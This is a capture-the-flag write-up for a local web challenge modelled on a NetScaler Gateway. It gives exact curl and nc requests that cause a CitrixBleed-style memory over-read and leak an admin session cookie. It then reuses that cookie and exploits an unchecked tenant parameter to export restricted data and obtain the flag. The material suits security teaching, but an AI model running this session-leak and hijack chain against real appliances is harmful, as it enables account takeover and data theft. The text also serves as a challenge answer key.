# Gateway Writeup

*web: medium*

## 1. Initial Recon

a NetScaler Gateway login page. server header says NSGW14.1 Python/3.12.16 and the footer says build 43.56. the right card gives the admin surface away:

```
Admin console: /admin/tenants, /admin/export?tenant=N
Tenants: 3 configured
```

![gateway login](screenshots/01-login.png)

touching `/admin/tenants` or `/admin/export` without a session just 302s to `/`.

the hint says freshly patched to 14.1-43.56 but it still answers a malformed login with more than it should. that's the CitrixBleed-2 family (CVE-2025-5777): a malformed login makes the appliance over-read memory and prepend it to the response.

## 2. Normal Login

a normal post just initializes a session:

```
$ curl -s -i -X POST http://localhost:8110/p/u/doAuthentication.do -d 'login=guest&passwd=guest'
HTTP/1.0 200 OK
Set-Cookie: NSC_AAA=34a8b95bf23d2d929d24e38d62822f38; Path=/

Initialized=1
NSC_AAA=34a8b95bf23d2d929d24e38d62822f38; path=/
```

that cookie is an unprivileged user, `/admin/tenants` still redirects to `/`.

## 3. Malformed Login = Memory Overread

the trick is to send a body with no `=` at all. a raw POST with body `login` (Content-Length 5):

```
$ printf 'POST /p/u/doAuthentication.do HTTP/1.1\r\nHost: localhost:8110\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 5\r\nConnection: close\r\n\r\nlogin' | nc localhost 8110
HTTP/1.0 200 OK
Content-Type: text/plain
Content-Length: 271

Initialized=0
; GET / HTTP/1.1; Accept: text/html; POST /p/u/doAuthentication.do; NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40; POST /p/u/doAuthentication.do; NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40; ...
```

instead of `Initialized=1` we get `Initialized=0` followed by ~200 bytes of appliance memory: a pool of recent AAA request records that rotates on every request. each record looks like:

```
NSC_AAA=<32 hex>; user=<name>; <METHOD> <path>;
```

the parser expects key=value pairs and walks off the end of the buffer when a token has no `=`, then formats adjacent memory into the response.

![malformed login leak](screenshots/02-malformed-leak.png)

## 4. Leaking an Admin Session

sent the malformed login a few times and scraped the `NSC_AAA` values out of the response. most records are my own `user=guest` logins. but one record has no `user=` field at all:

```
POST /p/u/doAuthentication.do; NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40;
```

that's an internal/admin session token (it's seeded into the pool, the leak is the only place it shows up since there's no `user=` field for it). the token is random per instance. dropped it into the cookie:

```
$ curl -s -H 'Cookie: NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40' http://localhost:8110/admin/tenants
```

now we're in the admin console, session scope tenant 1 (ops-internal). tenants:

```
1  ops-internal                 gold        /admin/export?tenant=1
2  field-services               silver      /admin/export?tenant=2
3  acquisition-due-diligence    restricted  /admin/export?tenant=3
```

![admin tenants](screenshots/03-admin-tenants.png)

## 5. Tenant Scope Bypass

the session is scoped to tenant 1 but the export endpoint doesn't check that. tenant 3 is the restricted one:

```
$ curl -s -H 'Cookie: NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40' 'http://localhost:8110/admin/export?tenant=3'
...
<pre>rectf26{0v3rr34d_t0_s3ss10n_t0_1d0r}</pre>
```

![tenant 3 export](screenshots/04-export-flag.png)

two bugs chained: the memory overread leaks a privileged session token, then the export endpoint lets that session read any tenant.

```
rectf26{0v3rr34d_t0_s3ss10n_t0_1d0r}
```
